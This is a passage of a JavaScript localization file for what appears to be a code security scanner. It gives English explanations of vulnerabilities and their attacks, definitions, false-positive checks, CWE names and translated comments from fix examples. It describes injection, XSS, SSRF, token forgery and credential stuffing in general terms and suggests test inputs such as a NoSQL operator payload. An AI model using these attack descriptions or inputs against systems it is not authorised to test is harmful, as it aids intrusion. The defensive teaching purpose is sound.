    attack: 'With credential stuffing, the attacker tries email and password combinations leaked from other websites (there are lists with billions), taking advantage of the fact that many people reuse them; with brute force, they try common passwords against specific accounts. Tools such as Hydra or OpenBullet make thousands of attempts per minute, spread across proxies to dodge IP blocks.',
    impact: 'An attacker could take over user accounts at scale, and the attempts could overload the server.',
  },
  'repo-no-gitignore': {
    attack: 'It is not an attack in itself, but what makes one easier: a «git add .» commits the .env, private keys or local databases. Then tools such as trufflehog or gitleaks, and the bots watching GitHub, find them in the repository or its history.',
    impact: 'Passwords, keys or users’ data could end up in view of anyone with access to the repository, without anyone doing it on purpose.',
  },

  'dep-vulnerable': {
    attack: 'Each advisory (CVE or GHSA) states the affected versions and often links to a proof of concept. The attacker does not need to know your code: they identify the library and its version by its fingerprint (headers, static file names, error messages, an exposed package.json) and launch the published exploit. Whether the flaw is exploitable depends on your application using the affected part of the library.',
    impact: 'It depends on the specific flaw: from the application crashing to an attacker running code on the server or stealing data. The severity and details of each published flaw indicate what to fix first.',
  },

  'web-no-https': S_CLEAR, 'web-mixed': S_CLEAR, 'web-form-http': S_CLEAR,
  'web-csp-unknown': {
    attack: 'Content-Security-Policy tells the browser which origins it may load and run scripts from. Without it, an XSS can run inline scripts, load code from any domain and send the stolen data wherever it likes. With a strict policy (script-src with nonces or hashes, without «unsafe-inline»), the same XSS is blocked or heavily limited.',
    impact: 'If the website had an XSS flaw, it would have its full impact: session theft and actions on behalf of users.',
  },
};

/** Plain version of the attack, keyed by the first id of each group in PLAIN_GROUPS (js/explain.js). */
export const PLAIN_EN = {
  'secret-aws': 'There are programs that constantly read what is published on GitHub and recognize keys as soon as they appear. A published key is usually put to use within minutes, and deleting it afterwards is not enough: it remains in the history.',
  'secret-google': 'This key usually travels inside the website or app, so anyone can copy it from there. If it has no restrictions, it works just as well from someone else’s website, and the cost is charged to the project’s account.',
  'secret-jwt': 'This code works like an access key: whoever has it gets in as that user, without needing their password. Copying it from the file and using it is enough.',
  'inj-eval': 'The attacker writes instructions instead of normal text, and the application obeys them: on the server, to read or delete data; in the browser, to steal the session of whoever visits the page.',
  'inj-sql-template': 'Instead of normal data, the attacker types a fragment of a query into the form or the address, and the database returns what they ask for: other tables, every user or access without a password.',
  'inj-cmd-js': 'The attacker adds a command of their own to the end of the data, and the server runs it too, as if it were part of the program.',
  'inj-nosql': 'Instead of a password, the attacker sends a condition such as “any password will do”. If the code passes what it receives straight to the database, the condition is met and they get in without knowing the password.',
  'inj-regex-user': 'Some texts make this search take an enormous time to finish. Sending just a few is enough to keep the server busy and stop it answering everyone else.',
  'inj-gha-script': 'Opening an issue or a pull request with a crafted title is enough for GitHub to run whatever the attacker wants, with the repository’s permissions.',
  'xss-php-interp': 'The attacker writes a small program instead of normal text, for example in a comment, their username or a link. That program runs in the browser of whoever views the page, with their session open.',
  'ac-path-traversal-js': 'By changing the file name in the request, the attacker leaves the intended folder and asks for other files on the server, such as the one holding the database passwords.',
  'ac-php-include': 'By changing the file name in the request, the attacker makes the website load another file from the server. If they manage to load one containing their own code, such as an uploaded image, the website runs it.',
  'ac-ssrf': 'The attacker gives an internal address, one only reachable from inside, and the server returns what is there, for example the cloud account’s keys.',
  'ac-open-redirect': 'The attacker sends a link that starts with the legitimate website’s address, so it looks trustworthy, but opening it leads to a fake copy. There the victim enters their password believing they are on the original website.',
  'ac-csrf-disabled': 'While the user has their session open, a malicious website makes their browser send requests to the application without them noticing. The application believes the user made them: changing their email or password, or making a payment.',
  'ac-firebase-open': 'The details for connecting to the database are visible in the website or app, as is usual. But with these rules the database lets anyone read and write, so connecting is enough to take or change everything.',
  'ac-public-bucket': 'The name of the file store can usually be guessed or appears on the website. If it is open, anyone can list and download its contents, such as backups or users’ documents.',
  'ac-chmod-777': 'Any user on the machine can modify these files. Whoever gets in with an unprivileged account can alter them so that, when a program with more permissions uses them, whatever they want runs.',
  'ac-gha-permissions': 'The repository’s automated workflows have permission to change everything. If any step in the workflow fails or is tricked, whoever controls it can push code, publish releases or change the configuration.',
  'cfg-cors-any': 'Normally the browser does not let one website read what another one returns. This setting removes that protection: any website users visit could read the data the server returns to them.',
  'cfg-flask-debug': 'Debug mode leaves open a console from which commands run on the server. If it is reachable from the Internet, whoever finds it can end up controlling the machine.',
  'cfg-debug-true': 'Causing an error on purpose is enough, for example by typing something unexpected into a form. The error page shows how the application is built and, sometimes, private data, which makes other attacks easier.',
  'cfg-allowed-hosts': 'The attacker requests a password reset for another person, but tricks the website into making the email link point to their own server. If the victim opens it, the attacker receives the code and changes the password.',
  'cfg-cookie-insecure': 'Without these protections, the cookie can be stolen from the page itself, travel unencrypted or be sent from other websites, and whoever obtains it gets in as that user.',
  'cfg-dir-listing': 'There are programs that try common folder names and download everything they find, such as forgotten backups.',
  'cfg-docker-privileged': 'A container is there to isolate the application from the rest of the machine. With this option that isolation disappears: whoever gets into the application has, in practice, control of the whole server.',
  'cfg-open-ssh': 'There are programs that sweep the whole Internet looking for open access points like this one. As soon as they find it, they try common passwords or known flaws, continuously.',
  'crypto-tls-off': 'An attacker on the same network, for example a public Wi-Fi, pretends to be the server and reads or changes everything sent, passwords included.',
  'crypto-http': 'Anyone on the same network, such as a public Wi-Fi, can read or change the data on the way: passwords, sessions or the page’s content.',
  'crypto-weak-hash': 'If the users table leaks, this method is so fast to test that an ordinary computer recovers most of the passwords in a short time.',
  'crypto-weak-cipher': 'A computer within anyone’s reach can break this encryption, and whatever it protects can be read as if it were not protected.',
  'crypto-weak-random': 'If these numbers are used for reset codes or sessions, whoever sees a few can guess the next ones and get into other accounts.',
  'auth-jwt-none': 'The attacker takes their own token, swaps their name for another user’s or gives themselves the administrator role, and the application accepts it.',
  'auth-jwt-weak-secret': 'The key protecting the tokens is easy to guess. With a single token, the attacker can try millions of keys on their own computer and, once they hit it, forge tokens for any user.',
  'auth-default-creds': 'They are the first thing anyone trying to get in will try, and they often work.',
  'int-pickle': 'The attacker prepares data that, when read, runs whatever they want on the server.',
  'int-sri': 'If someone modifies that file on the origin server, the website starts running their version in every visitor’s browser.',
  'int-gha-unpinned': 'If someone moves that tag to point at a malicious version, it runs in the repository the next time the workflow is triggered.',
  'int-gha-prt': 'Anyone can propose changes to the repository. This workflow runs the code of those proposals with the project’s permissions and keys, so proposing a crafted change is enough.',
  'docker-add-url': 'If someone modifies the file at its source, the image will include that version without anyone noticing.',
  'docker-latest': 'The base can change without notice, with new bugs or, if someone has tampered with it, with malicious code.',
  'docker-secret-env': 'Keys set this way stay stored inside the image, even if they are deleted later. Anyone who can download the image can read them with a simple command.',
  'log-sensitive': 'A password or token written to the logs can be seen by anyone with access to them, in any of the systems they are copied to.',
  'exc-empty-catch': 'If what fails is a check, such as a permission check, an attacker can trigger that failure on purpose and bypass it.',
  'mob-android-debuggable': 'With the phone and a cable, anyone can reach the app’s private data and change its behavior while it runs.',
  'mob-android-backup': 'With the phone unlocked for a few minutes and a cable, someone can extract a copy of all the app’s data, such as sessions and messages, without leaving a trace.',
  'mob-android-provider-exported': 'A malicious app installed on the same phone can request that data without any special permission.',
  'mob-webview-js-bridge': 'If the app shows a third-party page, for example an ad, that page can use the app’s internal functions, such as reading the user’s token.',
  'mob-webview-file-access': 'If someone gets the app to open a page of theirs, that page can read the app’s private files and send them out.',
  'mob-world-readable': 'A malicious app installed on the same phone can read or modify this file without needing any permission.',
  'mob-insecure-storage': 'Whoever has access to the phone, a backup or a modified phone can read the token or password directly.',
  'mob-ios-keychain-always': 'If someone gets hold of the phone, they do not need the unlock code to reach this data.',
  'mob-no-obfuscation': 'Anyone can download the app and turn it back into code almost identical to the original. That way they see how it works inside, look for flaws and find any keys it contains.',
  'api-mass-assign-js': 'When saving a form, such as the profile one, the attacker adds a field the form does not have, such as “is administrator”, and it is saved too.',
  'api-unbounded-limit': 'The attacker asks for millions of results at once instead of a few. By repeating it a handful of times, the server is overwhelmed and stops responding.',
  'api-graphql-introspection': 'With a single query, the attacker obtains the list of everything the server offers, including internal or administration parts. It is like leaving a building’s floor plan in view with all its doors marked.',
  'api-graphql-no-limits': 'The attacker writes a single request that asks for data within data, over and over. One request like that is enough to leave the server without resources.',
  'api-admin-no-auth': 'Administration pages have easy-to-guess names. If nobody checks who comes in, anyone who tries those names can use them.',
  'api-bola-js': 'The attacker changes their order number to the next one and, since nobody checks who it belongs to, sees other users’ orders one after another.',
  'file-env': 'No special knowledge is needed: opening the file is enough. And even if it is deleted, it remains in the Git history, where programs look for it.',
  'repo-no-security-md': 'It is not an attack in itself. If someone finds a flaw and does not know how to report it privately, they may publish it directly or say nothing, and an attacker could learn of it before the team does.',
  'repo-no-dep-updates': 'Library flaws are published together with the affected versions. Some attackers look for projects still using those versions to exploit the already-known flaw.',
  'repo-no-lockfile': 'Every install downloads the newest versions of the libraries, whatever they are. If one of them is published with a bug or malicious code, it enters the project without anyone reviewing it.',
  'docker-root': 'If an attacker gets in through another flaw, they have every permission inside the container and find it easier to jump to the machine.',
  'repo-no-helmet': 'Without these instructions, other flaws are much easier to exploit, such as session theft.',
  'repo-no-rate-limit': 'Nothing stops passwords from being tried endlessly. The attacker tries thousands per minute, or uses passwords leaked from other websites, until one works.',
  'repo-no-gitignore': 'It is not an attack in itself, but what makes one easier: without this list, it is easy to commit by mistake files with keys or private data, which anyone can then download.',
};

/** Definition of the term in the title, keyed by the first id of each group in DEFINE_GROUPS (js/explain.js). */
export const DEFINE_EN = {
  'secret-aws': 'An exposed secret is a password, key or token that has been left in view of anyone who can read the code, and that allows a service to be used on its owner’s behalf.',
  'secret-google': 'An API key identifies a project to an external service; if it is not restricted, whoever copies it can use it as if they were that project.',
  'inj-eval': 'Code injection occurs when an application runs as instructions a piece of text that may come from outside.',
  'inj-sql-template': 'SQL injection occurs when data a user types becomes part of the command the database receives, instead of being treated only as data.',
  'inj-cmd-js': 'Command injection occurs when text someone else can write is included in a command to the operating system, letting them add commands of their own.',
  'inj-nosql': 'NoSQL injection occurs when data a user sends is used as a database filter and, instead of values, can contain conditions.',
  'inj-regex-user': 'ReDoS is a denial of service through regular expressions: a crafted text makes a search take so long that the server stops responding.',
  'xss-php-interp': 'Cross-site scripting (XSS) occurs when a website displays content without neutralizing it, and that content includes code that runs in the browser of whoever visits the page.',
  'ac-path-traversal-js': 'Path traversal occurs when an application opens a file whose name comes from the user, who can climb out of the intended folder to read other files on the server.',
  'ac-php-include': 'File inclusion (LFI) occurs when a PHP website loads and runs a file whose name the user can decide.',
  'ac-ssrf': 'Server-side request forgery (SSRF) occurs when the server visits an address the user chooses, which can be used to reach internal systems not accessible from outside.',
  'ac-open-redirect': 'An open redirect occurs when a website sends the visitor to an address given in the link itself, without checking that it belongs to the same website.',
  'ac-csrf-disabled': 'Cross-site request forgery (CSRF) occurs when another website gets users’ browsers to perform actions on this one, taking advantage of their open session.',
  'ac-firebase-open': 'An access control flaw occurs when an application does not properly check who may view or modify each resource.',
  'api-bola-js': 'An insecure direct object reference (IDOR) occurs when changing a number in the request is enough to see another person’s data, because ownership is not checked.',
  'ac-chmod-777': 'The principle of least privilege states that each component should have only the permissions it needs: with more, any flaw in it causes much more damage.',
  'cfg-cors-any': 'CORS is the mechanism that determines which other websites may read a server’s responses from the browser; if it is too open, any website can.',
  'cfg-flask-debug': 'Debug mode is intended for development: it shows internal details of the application that should never be visible on a published website.',
  'cfg-php-errors': 'An information leak occurs when an application shows internal details, such as paths, versions or configuration, that help an attacker prepare other attacks.',
  'cfg-allowed-hosts': 'Host header poisoning occurs when an application trusts the domain each request states, a value anyone can forge.',
  'cfg-cookie-insecure': 'The session cookie is what keeps each user signed in; the browser offers options to protect it, but they must be enabled explicitly.',
  'cfg-dir-listing': 'Directory listing is a web server feature that, when a folder has no page of its own, shows the list of everything it contains.',
  'cfg-open-ssh': 'An administration port is an access point for managing a machine remotely; open to the whole Internet, anyone can try to get in through it.',
  'crypto-tls-off': 'Certificate verification is the check an encrypted connection performs to make sure it is communicating with the genuine server and not an impostor.',
  'crypto-http': 'Unencrypted traffic is information that travels across the Internet as-is, so anyone on the same network can read or modify it.',
  'crypto-weak-hash': 'A hash is a digital fingerprint of a piece of data, used to store passwords or check that a file has not changed; old algorithms no longer withstand the power of today’s computers.',
  'crypto-weak-cipher': 'Weak encryption is an old or misconfigured encryption method that today can be broken with means within anyone’s reach.',
  'crypto-weak-random': 'Predictable randomness occurs when codes, tokens or passwords are generated with numbers that look random but can be guessed.',
  'auth-jwt-none': 'A JWT is the token that identifies a user after signing in; its signature is the only thing preventing someone from modifying it or forging one.',
  'auth-default-creds': 'Default credentials are usernames and passwords that come preset from the factory and are published on the Internet.',
  'int-pickle': 'Insecure deserialization occurs when an application rebuilds external data in a format that can contain instructions.',
  'int-sri': 'Integrity verification (SRI) is a fingerprint the website states for each file it loads from another server, which the browser checks before running it.',
  'int-gha-unpinned': 'The supply chain is all the third-party code a project depends on, such as libraries, images or actions; if a piece changes or is tampered with, the problem reaches the project.',
  'dep-vulnerable': 'A vulnerable dependency is a library the project uses that has security flaws already published.',
  'log-sensitive': 'Logs are the application’s activity records; they are usually copied to many systems and consulted by more people than the database.',
  'exc-empty-catch': 'Catching an error is deciding what the program does when something fails; if it silently ignores it, failures go unnoticed, security ones included.',
  'mob-android-debuggable': 'A debuggable app is an app in test mode, which allows it to be inspected and its behavior modified while it runs.',
  'mob-android-backup': 'Android backups can include each app’s private data, and that backup can be extracted from the phone with a cable.',
  'mob-android-provider-exported': 'A ContentProvider is the component of an Android app that shares data with other apps on the same phone.',
  'mob-webview-js-bridge': 'A WebView is a window inside the app that shows web pages; what those pages can do inside the app depends on its configuration.',
  'mob-world-readable': 'Insecure storage occurs when an app stores sensitive data on the phone in a way that other apps, or whoever has the phone, can read.',
  'mob-no-obfuscation': 'Obfuscating code means transforming it when building the app so that, if someone downloads it, it is hard to understand how it works.',
  'api-mass-assign-js': 'Mass assignment occurs when an application saves every field that arrives in a request, including those the user should not be able to change.',
  'api-serializer-all-fields': 'Excessive data exposure occurs when an API returns or accepts more fields than needed, including some internal ones.',
  'api-unbounded-limit': 'Unrestricted resource consumption occurs when a single request can demand so much work that the server has no capacity left for everyone else.',
  'api-graphql-introspection': 'Introspection is a GraphQL feature that returns the complete map of everything that can be requested from the API.',
  'file-db': 'A data leak occurs when private information, such as users’ data, is within reach of someone who should not see it.',
  'repo-no-security-md': 'A vulnerability disclosure policy explains to whoever finds a flaw how to report it privately before making it public.',
  'repo-no-helmet': 'HTTP security headers are instructions a website sends the browser to protect itself, for example which sites to accept scripts from.',
  'repo-no-rate-limit': 'A brute-force attack consists of trying passwords one after another, automatically, until one is right.',
  'repo-no-gitignore': 'The .gitignore file is the list of files Git must never commit to the repository.',
};

export const CHECK_EN = {
  'secret-entropy': 'Look for that value in the dashboard of the service it belongs to. If it exists there, it is a real secret; if it is a public identifier, a hash or test data, the warning can be ignored.',
  'ac-php-include-var': 'Find where the included variable comes from. If its value comes from a fixed list controlled by the application (for example, an array of allowed pages), it is safe; if it can come from the URL, a form or a cookie, it is a real problem.',
  'inj-cmd-java': 'Look at what is passed to exec(). If it is a fixed command, with nothing coming from the user or from outside, there is no risk; if any part of the command is built from outside data, it is a real problem.',
  'xss-insertadjacent': 'Check where the inserted content comes from. If it is fixed HTML written in the code itself, with no user data, it is safe; if it includes something a user wrote or that arrives from the server unescaped, it is a real problem.',
  'xss-document-write': 'Look at what is written. Fixed text or a script from a trusted address is not dangerous; if it includes data from the URL (location, parameters) or something the user types, it is.',
  'xss-template-safe': 'Check what content is marked as safe. If it is HTML generated by the code itself, there is no problem; if it contains something a user wrote (a comment, a name, a message), it is a real problem.',
  'xss-ruby': 'Check what content is shown unescaped. If it is HTML generated by the code itself, there is no problem; if it contains something a user wrote (a comment, a name, a message), it is a real problem.',
  'inj-nosql': 'See whether the request is validated before the query (with a schema or by copying only the expected fields). If it arrives unvalidated, someone can send operators such as {"$ne": null} instead of a value, and that is a real problem.',
  'cfg-cors-default': 'If the API is public and uses no cookies or sessions (open data, for example), accepting any origin is reasonable. If users log in, the origins should be limited to the site’s own domains.',
  'crypto-http': 'Try the address with https:// instead of http://. If it works, just change it. If it is an example or documentation address, or an identifier that is never visited (such as XML schema ones), the warning can be ignored.',
  'auth-jwt-decode-js': 'Check whether the token is verified with jwt.verify() before it gets here, for example in a middleware in another file. If it is verified earlier, decode() only reads the data and there is no problem; if not, anyone can forge a token.',
  'int-java-deser': 'Look at where the data being read comes from. If it is files that only the application itself creates, the risk is low; if it arrives over the network, in a request or in a file a user can upload, it is a real problem.',
  'log-sensitive': 'Look at exactly what is written. If only the word appears (for example, “incorrect password”), there is no problem; if the value of the password or token is written, it is a real problem.',
  'mob-webview-js-bridge': 'Check which pages that WebView loads. If it only shows the app’s own content bundled with it, the risk is low; if it can open pages from the Internet, any of them could use the exposed functions.',
  'mob-insecure-storage': 'Look at what is stored. If it is a preference and only the name is misleading (for example, whether the user has seen the welcome screen), there is no problem; if the value of a token, a password or a PIN is stored, it should go into the system’s secure store (Keychain or Keystore).',
  'api-mass-assign-js': 'Check whether the request is validated first with a schema that only allows the expected fields. If not, try sending an extra field such as role or isAdmin: if it is saved, it is a real problem.',
  'api-unbounded-limit': 'Check whether that number has a maximum (for example, Math.min(limit, 100)). If it does, there is no problem; if not, try asking for limit=1000000 and measure how long the response takes.',
  'api-admin-no-auth': 'See whether permissions are checked for the whole group of routes (for example, with router.use(requireAdmin)) or in the web server in front. If so, the route is protected even though it does not show here.',
  'api-bola-js': 'Check whether, after looking up the record, the code checks that it belongs to the logged-in user (or whether the query already filters by them). Try requesting the id of another user’s record: if it is returned, it is a real problem.',
  'api-bola-py': 'Check whether, after looking up the record, the code checks that it belongs to the logged-in user (or whether the query already filters by them). Try requesting the id of another user’s record: if it is returned, it is a real problem.',
  'repo-no-helmet': 'If the security headers are set by another component (a proxy such as Nginx, Cloudflare or the hosting platform), helmet is not needed. This can be checked by scanning the published website on securityheaders.com.',
  'repo-no-rate-limit': 'If the limit is applied by another component (a proxy, an external login service or the hosting platform), it is not needed in the code. This can be checked by trying to log in many times in a row with a wrong password.',
  'web-csp-unknown': 'Scan the website on securityheaders.com: if Content-Security-Policy appears in the headers, the website already has a CSP and the warning can be ignored.',
  'api-graphql-no-limits': 'If the GraphQL server has limits on by default, or they are configured outside the code, there is no problem. This can be tested by sending a deeply nested query: if the server rejects it, it is protected.',
};

/** Official CWE names (https://cwe.mitre.org). */
export const CWE_EN = {
  22: 'Path Traversal', 78: 'OS Command Injection', 79: 'Cross-site Scripting (XSS)', 89: 'SQL Injection', 95: 'Eval Injection',
  98: 'PHP Remote File Inclusion', 200: 'Exposure of Sensitive Information', 209: 'Sensitive Information in an Error Message',
  250: 'Execution with Unnecessary Privileges', 284: 'Improper Access Control', 295: 'Improper Certificate Validation',
  306: 'Missing Authentication for Critical Function', 307: 'Improper Restriction of Excessive Authentication Attempts',
  312: 'Cleartext Storage of Sensitive Information', 319: 'Cleartext Transmission of Sensitive Information',
  321: 'Use of Hard-coded Cryptographic Key', 327: 'Use of a Broken or Risky Cryptographic Algorithm', 328: 'Use of Weak Hash',
  338: 'Use of Cryptographically Weak PRNG', 347: 'Improper Verification of Cryptographic Signature', 352: 'Cross-Site Request Forgery (CSRF)',
  353: 'Missing Support for Integrity Check', 390: 'Detection of Error Condition Without Action', 396: 'Declaration of Catch for Generic Exception',
  489: 'Active Debug Code', 494: 'Download of Code Without Integrity Check', 502: 'Deserialization of Untrusted Data',
  522: 'Insufficiently Protected Credentials', 530: 'Exposure of Backup File to an Unauthorized Control Sphere',
  532: 'Sensitive Information in Log File', 538: 'Sensitive Information in an Externally-Accessible File or Directory',
  548: 'Exposure of Information Through Directory Listing', 601: 'Open Redirect', 614: 'Sensitive Cookie Without “Secure” Attribute',
  639: 'Authorization Bypass Through User-Controlled Key', 640: 'Weak Password Recovery Mechanism', 693: 'Protection Mechanism Failure',
  732: 'Incorrect Permission Assignment for Critical Resource', 749: 'Exposed Dangerous Method or Function',
  770: 'Allocation of Resources Without Limits', 798: 'Use of Hard-coded Credentials', 829: 'Inclusion of Functionality from Untrusted Control Sphere',
  915: 'Mass Assignment', 916: 'Password Hash With Insufficient Computational Effort', 918: 'Server-Side Request Forgery (SSRF)',
  926: 'Improper Export of Android Application Components', 942: 'Permissive Cross-domain Policy', 943: 'Improper Neutralization in Data Query Logic (NoSQL)',
  1004: 'Sensitive Cookie Without “HttpOnly” Flag', 1333: 'Inefficient Regular Expression Complexity (ReDoS)',
  1357: 'Reliance on Insufficiently Trustworthy Component', 1392: 'Use of Default Credentials', 1395: 'Dependency on Vulnerable Third-Party Component',
};

/** Labels of the other references (LINK in js/explain.js), by their Spanish label. */
export const LINK_EN = {
  'Android: configuración de seguridad de red': 'Android: network security configuration',
  'Android: riesgos de seguridad comunes': 'Android: common security risks',
  'Apple: evitar conexiones de red inseguras': 'Apple: preventing insecure network connections',
  'Firebase: evitar reglas inseguras': 'Firebase: avoid insecure rules',
  'GitHub: añadir una política de seguridad': 'GitHub: adding a security policy',
  'GitHub: configurar Dependabot': 'GitHub: configuring Dependabot',
  'GitHub: endurecer la seguridad de GitHub Actions': 'GitHub: security hardening for GitHub Actions',
  'GitHub Security Lab: «pwn requests» en Actions': 'GitHub Security Lab: “pwn requests” in Actions',
  'MDN: Subresource Integrity': 'MDN: Subresource Integrity',
  'OWASP: inyección de código': 'OWASP: Code Injection',
  'OWASP MASVS (estándar de seguridad móvil)': 'OWASP MASVS (mobile security standard)',
  'OWASP: Path Traversal': 'OWASP: Path Traversal',
  'OWASP: ReDoS (denegación de servicio con expresiones regulares)': 'OWASP: ReDoS (regular expression denial of service)',
};

export const LANG_LABEL_EN = { html: 'HTML / templates', env: 'Configuration', rules: 'Firebase rules', text: 'Files' };

/** Spanish text inside the code examples and its English version (replaced as-is). */
export const CODE_EN = [
  ['El SDK lee las credenciales del entorno o del rol IAM del servidor', 'The SDK reads the credentials from the environment or the server’s IAM role'],
  ['boto3 usa AWS_ACCESS_KEY_ID / AWS_SECRET_ACCESS_KEY del entorno, o el rol IAM', 'boto3 uses AWS_ACCESS_KEY_ID / AWS_SECRET_ACCESS_KEY from the environment, or the IAM role'],
  ['guardado en Settings → Secrets', 'stored in Settings → Secrets'],
  ['Solo en el servidor; en el navegador usa la clave publicable (pk_…)', 'Only on the server; in the browser use the publishable key (pk_…)'],
  ['En el navegador: cualquiera puede verla en las herramientas de desarrollo', 'In the browser: anyone can see it in the developer tools'],
  ['En tu servidor; el navegador llama a tu API, no al proveedor', 'On your server; the browser calls your API, not the provider'],
  ['lee ANTHROPIC_API_KEY del entorno', 'reads ANTHROPIC_API_KEY from the environment'],
  ['Clave sin restricciones en Google Cloud Console', 'Unrestricted key in Google Cloud Console'],
  ['Si debe estar en el navegador: restríngela por dominio y por API en', 'If it must be in the browser: restrict it by domain and by API in'],
  ['Google Cloud Console → Credenciales. Si no, muévela al servidor:', 'Google Cloud Console → Credentials. Otherwise, move it to the server:'],
  ['La clave vive en el servidor o en un gestor de secretos (Vault, AWS Secrets Manager)', 'The key lives on the server or in a secrets manager (Vault, AWS Secrets Manager)'],
  ['En pruebas, genera un token falso con un secreto de pruebas', 'In tests, generate a fake token with a test secret'],
  ['config.properties: el valor real llega del entorno', 'config.properties: the real value comes from the environment'],
  ['para datos', 'for data'],
  ['para elegir una acción', 'to choose an action'],
  ['solo admite literales: números, listas, dicts…', 'only accepts literals: numbers, lists, dicts…'],
  ['Lista cerrada de operaciones permitidas', 'Closed list of allowed operations'],
  ['o con un ORM: User.findByPk(req.params.id)', 'or with an ORM: User.findByPk(req.params.id)'],
  ['Sin shell: el valor es un argumento, nunca una orden', 'No shell: the value is an argument, never a command'],
  ['Lista de argumentos y sin shell', 'A list of arguments and no shell'],
  ['"IP no válida"', '"Invalid IP"'],
  ['"host no válido"', '"invalid host"'],
  ['sin shell: host es un argumento', 'no shell: host is an argument'],
  ['Si necesitas RegExp, escapa el texto:', 'If you need a RegExp, escape the text:'],
  ['llega como dato, no como código', 'arrives as data, not as code'],
  ['<p>Hola, ', '<p>Hello, '],
  ['"Hola, "', '"Hello, "'],
  ['si de verdad necesitas HTML', 'if you really need HTML'],
  ['solo texto', 'text only'],
  ['Si debe ser HTML:', 'If it must be HTML:'],
  ['Deja que Angular lo sanee:', 'Let Angular sanitize it:'],
  ['Si debe permitir algo de HTML, sanéalo antes en Python:', 'If it must allow some HTML, sanitize it first in Python:'],
  ['Solo rutas internas: empiezan por "/" pero no por "//" ni "/\\"', 'Internal paths only: they start with "/" but not with "//" or "/\\"'],
  ['Quita @csrf_exempt y añade {% csrf_token %} en el formulario', 'Remove @csrf_exempt and add {% csrf_token %} to the form'],
  ['Spring Security: CSRF activo (por defecto) para sesiones con cookie', 'Spring Security: CSRF on (the default) for cookie sessions'],
  ['Para compartir un archivo: URL firmada con caducidad', 'To share a file: a signed URL that expires'],
  ['lo mínimo; añade solo lo que el job necesite', 'the minimum; add only what the job needs'],
  ['Depuración solo en tu máquina: FLASK_DEBUG=1 flask run', 'Debugging only on your machine: FLASK_DEBUG=1 flask run'],
  ['En producción: gunicorn app:app', 'In production: gunicorn app:app'],
  ['.env de producción', 'production .env'],
  ['solo lo que haga falta', 'only what is needed'],
  ['tu IP o la de la VPN/bastión', 'your IP or the VPN/bastion one'],
  ['los errores van al log del servidor', 'errors go to the server log'],
  ['Verificación activa (por defecto). Para una CA propia:', 'Verification on (the default). For your own CA:'],
  ['verifica por defecto', 'verifies by default'],
  ['Contraseñas: un algoritmo lento y con sal', 'Passwords: a slow, salted algorithm'],
  ['Contraseñas: BCryptPasswordEncoder', 'Passwords: BCryptPasswordEncoder'],
  ['key: 32 bytes de un KMS/entorno', 'key: 32 bytes from a KMS/environment'],
  ['verifica firma y caducidad', 'verifies signature and expiry'],
  ['Secreto largo y aleatorio: openssl rand -base64 48', 'Long random secret: openssl rand -base64 48'],
  ['La primera vez, pide crear el administrador con una contraseña fuerte,', 'On first run, ask for the administrator to be created with a strong password,'],
  ['o lee una contraseña inicial aleatoria del entorno y obliga a cambiarla.', 'or read a random initial password from the environment and force a change.'],
  ['Si no queda otra:', 'If there is no other way:'],
  ['Si debes usar ObjectInputStream: in.setObjectInputFilter(filtro con clases permitidas)', 'If you must use ObjectInputStream: in.setObjectInputFilter(filter with allowed classes)'],
  ['el código de la PR se ejecuta sin secretos', 'the PR’s code runs without secrets'],
  ['Aún mejor, fija también el digest:', 'Better still, pin the digest too:'],
  ['En tiempo de ejecución:', 'At run time:'],
  ['(o Docker/K8s secrets)', '(or Docker/K8s secrets)'],
  ['Si registras objetos, oculta campos:', 'If you log objects, hide fields:'],
  ['"Token no válido"', '"Invalid token"'],
  ['"Entrada no válida"', '"Invalid input"'],
  ['detalles solo en el servidor', 'details only on the server'],
  ['"Algo salió mal"', '"Something went wrong"'],
  ['mensaje genérico', 'generic message'],
  ['Sin el atributo: Gradle lo pone a true solo en el buildType "debug"', 'Without the attribute: Gradle sets it to true only in the "debug" buildType'],
  ['O excluye lo sensible:', 'Or exclude what is sensitive:'],
  ['solo http para el servidor local de pruebas', 'http only for the local test server'],
  ['Si otras apps tuyas lo usan:', 'If other apps of yours use it:'],
  ['con protectionLevel', 'with protectionLevel'],
  ['Solo contenido propio por HTTPS y orígenes permitidos', 'Only your own content over HTTPS and allowed origins'],
  ['Contenido local servido como https:// con WebViewAssetLoader', 'Local content served as https:// with WebViewAssetLoader'],
  ['o no sobrescribas el método', 'or do not override the method'],
  ['Usa la validación por defecto. Para una CA propia, declárala en', 'Use the default validation. For your own CA, declare it in'],
  ['(<trust-anchors>), no en código.', '(<trust-anchors>), not in code.'],
  ['Sin badCertificateCallback: se valida el certificado.', 'No badCertificateCallback: the certificate is validated.'],
  ['Para pinning: SecurityContext con tu certificado o el paquete http_certificate_pinning.', 'For pinning: a SecurityContext with your certificate or the http_certificate_pinning package.'],
  ['validación del sistema', 'system validation'],
  ['Guárdalo en el Keychain (o con una librería como KeychainAccess)', 'Store it in the Keychain (or with a library such as KeychainAccess)'],
  ['solo los campos permitidos', 'only the allowed fields'],
  ['y limita también el coste por consulta', 'and also limit the cost per query'],
  ['En CI: secretos del proveedor (GitHub Actions secrets, etc.)', 'In CI: the provider’s secrets (GitHub Actions secrets, etc.)'],
  ['Para pruebas, usa datos inventados (fixtures o seeds)', 'For tests, use made-up data (fixtures or seeds)'],
  ['Política de seguridad', 'Security policy'],
  ['Si encuentras una vulnerabilidad, escríbenos a', 'If you find a vulnerability, write to us at'],
  ['(o usa "Report a vulnerability" en la pestaña Security de GitHub).', '(or use "Report a vulnerability" in GitHub’s Security tab).'],
  ['Respondemos en un máximo de 5 días laborables. Por favor, no la publiques', 'We reply within 5 working days at most. Please do not publish it'],
  ['hasta que haya una corrección.', 'until there is a fix.'],
  ['en CI, sin package-lock.json', 'in CI, without package-lock.json'],
  ['en local: genera package-lock.json y súbelo al repositorio', 'locally: generate package-lock.json and commit it'],
  ['en CI y producción: instala exactamente lo del lockfile', 'in CI and production: install exactly what the lockfile says'],
  ['requirements.txt (pip freeze > requirements.txt, o pip-tools)', 'requirements.txt (pip freeze > requirements.txt, or pip-tools)'],
  ['.gitignore (plantillas en github.com/github/gitignore)', '.gitignore (templates at github.com/github/gitignore)'],
  ['la versión indicada en «Actualizar a»', 'the version shown under “Update to”'],
  ['Empieza con Content-Security-Policy-Report-Only y ajústala', 'Start with Content-Security-Policy-Report-Only and fine-tune it'],
];
